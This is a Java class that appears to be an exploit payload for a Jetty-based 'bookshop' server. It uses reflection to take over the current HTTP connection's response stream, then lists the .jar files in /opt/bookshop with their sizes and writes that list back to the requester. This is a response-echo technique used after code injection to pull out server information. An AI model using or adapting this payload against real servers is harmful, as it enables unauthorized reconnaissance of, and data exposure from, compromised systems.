import java.nio.file.*;

public class JarSize {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try (java.util.stream.Stream<Path> st = Files.list(Paths.get("/opt/bookshop"))) {
      st.filter(p -> p.toString().endsWith(".jar")).forEach(p -> {
        try { sb.append(p.getFileName()).append("=").append(Files.size(p)).append("\n"); }
        catch (Exception e) {}
      });
    }
    echo(sb.toString());
  }
}
